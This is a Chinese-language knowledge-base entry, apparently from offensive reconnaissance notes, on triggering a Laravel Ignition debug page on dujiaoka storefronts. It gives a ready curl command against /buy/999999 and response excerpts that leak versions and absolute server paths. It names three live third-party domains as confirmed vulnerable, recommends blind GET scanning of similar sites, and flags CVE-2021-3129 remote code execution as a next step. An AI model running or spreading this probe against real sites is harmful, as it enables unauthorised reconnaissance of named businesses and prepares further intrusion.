# dujiaoka 生产 APP_DEBUG：GET /buy/{不存在gid} 一行触发 Ignition 调试页

> 本条目是**增量条目**：根因、原理与另一条触发路径（查单接口传空 order_sn，需先取 CSRF `_token`）见 **kb#27789**。本条只记更省事的 GET 触发与三站一致性证据。

## 0. 前置

- 目标为 dujiaoka（独角数卡）部署：nginx + PHP 7.4 + Laravel 6.x + `vendor/facade/ignition`
- 公网可达，零账号 / 零 Cookie / 零 Token，纯 GET 只读
- `curl -k --noproxy '*'` 直连；串行 ≥3s（本环境 mitm 代理池整体故障时也必须改直连，否则 502/TLS EOF 会被误判成"站点下线"）

## 1. 复现

```bash
curl -sS -k --noproxy '*' --path-as-is -A "$UA" -m 25 \
  -D hdr.txt -o dbg.html -w '%{http_code} %{size_download}\n' \
  "https://<目标域>/buy/999999"
```

命中回显（实测）：

```
HTTP/1.1 500 | size_download=598680 | server: nginx | content-type: text/html; charset=UTF-8
cache-control: no-cache, private
Set-Cookie: XSRF-TOKEN=... ; Set-Cookie: _session=...      # 2 个 Laravel 会话 Cookie
```

正文首行：

```
<!doctype html><html class="theme-light"><!--Symfony\Component\Debug\Exception\FatalThrowableError:
Argument 1 passed to App\Service\GoodsService::validatorG...
```

`<title>🧨 Argument 1 passed to App\Service\Goods</title>`

关键字段（正文 grep 直出）：

```
"framework_version":"6.20.42"
"laravel_version":"6.20.42"
"php_version":"7.4.34"
"application_path":"/www/wwwroot/store1.sorryios.com"
```

调用栈源码片段落盘样例（绝对路径逐条可读）：

```
/www/wwwroot/<域>/app/Http/Controllers/Home/HomeController
/www/wwwroot/<域>/app/Http/Middleware/DujiaoBoot.php
/www/wwwroot/<域>/app/Service/GoodsService.php
/www/wwwroot/<域>/public/index.php
```

附带：正文还会回显 dujiaoka 配置键名 `dujiaoka_config_get('geetest_id')` / `dujiaoka_config_get('geetest_key')`（本批值为空，未泄露密钥本体）。

## 2. 三站一致性（证明是同一套部署配置）

| 站点 | 状态 | 字节 | application_path |
|---|---|---|---|
| store1.sorryios.com | 500 | 598680 | /www/wwwroot/store1.sorryios.com |
| code.sorryios.vip | 500 | 598303 | 指向该站自己的目录 |
| sorryios.shop | 500 | 597546 | 指向该站自己的目录 |

三站均命中同一 `Argument 1 passed to App\Service\GoodsService::validatorG` 致命异常、均含 framework_version / application_path / ignition 标记。code 站使用独立 server 块与独立证书，仍复现 ⇒ 不是单站偶发。

## 3. 阴性对照（必须做，排除 catch-all 假阳性）

```
GET /zz<rand>   → 404 / 548B  server: nginx
GET /admin      → 404 / 548B
```

即 500 的 598KB 调试页只由 `/buy/{无效 gid}` 触发，不是全站兜底页伪造。

## 4. 证伪条件

- 换成有效商品 gid 返回 200 正常详情页 → 正常；
- 若 `/buy/{无效 gid}` 返回 200/404 而不是 500 → 该站 APP_DEBUG=false 或已修，本条在本站不成立；
- 若三站中只有一站 500 → 说明该站单独改过 `.env`，不要外推到整个部署族。

## 5. 未做 / 不计入结论

- 未取得 ignition 具体版本，CVE-2021-3129（需 ignition < 2.5.2 的 debug 文件写入 RCE）**未做任何验证**，仅作为后续可选方向。
- 本次全部为只读 GET，0 写入、0 口令提交。

## 6. 探测价值

比 kb#27789 的触发少两步（不用 GET /order-search 取 `_token`、不用 POST），可直接对同类 dujiaoka 站点做**纯 GET 盲扫**：`/buy/999999` 一发定生死，判据看 size 是否 >500KB 且含 `application_path`。